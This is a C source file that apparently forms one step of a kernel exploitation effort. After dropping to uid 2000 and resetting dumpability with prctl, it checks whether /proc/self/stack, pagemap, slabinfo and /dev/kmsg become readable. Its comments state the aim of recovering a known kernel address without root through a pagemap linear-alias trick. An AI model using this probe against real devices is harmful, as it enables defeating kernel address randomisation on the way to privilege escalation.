/* Is the whole "uid 2000 cannot read anything" wall caused by dumpability?
 *
 * setuid() sets mm->dumpable = SUID_DUMP_DISABLE.  __ptrace_may_access() then
 * refuses PTRACE_MODE_ATTACH for that task, which is exactly what
 * lock_trace() (used by /proc/<pid>/stack) and the pagemap access check use.
 * That would explain ALL the EACCES results measured in rounds 34-37 without
 * needing capabilities at all.
 *
 * prctl(PR_SET_DUMPABLE, 1) resets it.  If the wall is really dumpability,
 * then after that call /proc/self/stack and /proc/self/pagemap should work at
 * uid 2000 -- which would hand us back the linear-alias trick (and with it a
 * known kernel address) without any root.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <unistd.h>

static void probe(const char *path)
{
    int fd = open(path, O_RDONLY);
    printf("[df] %-28s fd=%d %s\n", path, fd, fd < 0 ? strerror(errno) : "OK");
    if (fd < 0) return;
    char b[512];
    ssize_t n = read(fd, b, sizeof b - 1);
    if (n > 0) { b[n] = 0; printf("[df]     first line: %.80s\n", b); }
    close(fd);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[df] uid before = %d\n", getuid());
    if (setgid(2000) || setuid(2000)) { printf("[df] setuid failed\n"); return 1; }
    printf("[df] uid after  = %d\n", getuid());

    printf("[df] --- BEFORE prctl(PR_SET_DUMPABLE,1) ---\n");
    probe("/proc/self/stack");
    probe("/proc/self/pagemap");

    if (prctl(PR_SET_DUMPABLE, 1, 0, 0, 0) != 0)
        printf("[df] prctl(PR_SET_DUMPABLE,1) failed: %s\n", strerror(errno));
    else
        printf("[df] prctl(PR_SET_DUMPABLE,1) ok\n");

    printf("[df] --- AFTER prctl(PR_SET_DUMPABLE,1) ---\n");
    probe("/proc/self/stack");
    probe("/proc/self/pagemap");
    probe("/proc/slabinfo");
    probe("/dev/kmsg");

    /* If pagemap works, try the full linear-alias computation. */
    void *p = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p != MAP_FAILED) {
        *(volatile char *)p = 0x5a;
        int fd = open("/proc/self/pagemap", O_RDONLY);
        if (fd >= 0) {
            uint64_t e = 0;
            off_t off = ((uintptr_t)p / 4096) * sizeof(e);
            if (pread(fd, &e, sizeof e, off) == (ssize_t)sizeof e)
                printf("[df] pagemap entry=%#llx present=%d pfn=%#llx\n",
                       (unsigned long long)e, (int)(e >> 63),
                       (unsigned long long)(e & ((1ull << 55) - 1)));
            close(fd);
        }
    }
    printf("[df] done\n");
    return 0;
}
